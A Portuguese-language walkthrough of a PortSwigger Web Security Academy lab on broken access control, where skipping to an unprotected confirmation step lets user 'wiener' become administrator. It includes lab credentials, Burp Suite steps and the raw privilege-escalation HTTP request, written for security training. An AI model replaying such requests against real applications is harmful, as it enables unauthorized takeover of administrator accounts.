# Lab 07 — Multi-Step Process with No Access Control on One Step

**Nível:** Practitioner  
**URL:** https://portswigger.net/web-security/access-control/lab-multi-step-process-with-no-access-control-on-one-step  
**Categoria:** Access Control

## Objetivo
Como `wiener`, pular a etapa protegida e enviar diretamente a confirmação para se tornar administrador e deletar `carlos`.

## Vulnerabilidade
O processo de elevação de privilégios tem múltiplas etapas. O controle de acesso está implementado na primeira etapa, mas a etapa de confirmação (`confirmed=true`) não verifica a autorização, permitindo que qualquer usuário pule diretamente para ela. Toda etapa de um processo multi-etapa deve ser protegida individualmente.

## Credenciais
- Admin: `administrator:admin`
- Usuário: `wiener:peter`

## Passos para resolver
1. Faça login como `administrator:admin` e acesse o painel admin.
2. Tente promover um usuário e intercepte as requisições no Burp Suite. Observe duas requisições:
   - Etapa 1 (formulário de upgrade): `POST /admin-roles` com `username=carlos&action=upgrade` → retorna página de confirmação.
   - Etapa 2 (confirmação): `POST /admin-roles` com `action=upgrade&username=carlos&confirmed=true`.
3. Anote o formato da etapa 2 (com `confirmed=true`).
4. Faça logout e entre como `wiener:peter`. Copie o cookie de sessão.
5. No Burp Repeater, monte a requisição da etapa 2 com o cookie de `wiener` e `username=wiener`.
6. Envie — a requisição será aceita sem verificar autorização.
7. Acesse `/admin` — agora você terá acesso.
8. Delete `carlos`.

## Requisições HTTP chave
Etapa 1 (protegida — bloqueada para wiener):
```http
POST /admin-roles HTTP/1.1
Host: seu-lab.web-security-academy.net
Cookie: session=[cookie-do-wiener]
Content-Type: application/x-www-form-urlencoded

username=carlos&action=upgrade
```

Etapa 2 (não protegida — funciona para wiener):
```http
POST /admin-roles HTTP/1.1
Host: seu-lab.web-security-academy.net
Cookie: session=[cookie-do-wiener]
Content-Type: application/x-www-form-urlencoded

action=upgrade&confirmed=true&username=wiener
```

## Por que funciona
A etapa de confirmação é frequentemente esquecida pelos desenvolvedores ao implementar controles de acesso. O servidor verifica autorização apenas na etapa inicial (ao renderizar o formulário de confirmação), mas não re-verifica quando a confirmação real é enviada. Um atacante pode enviar diretamente a requisição da etapa 2, pulando completamente a etapa 1 que tem o controle de acesso.
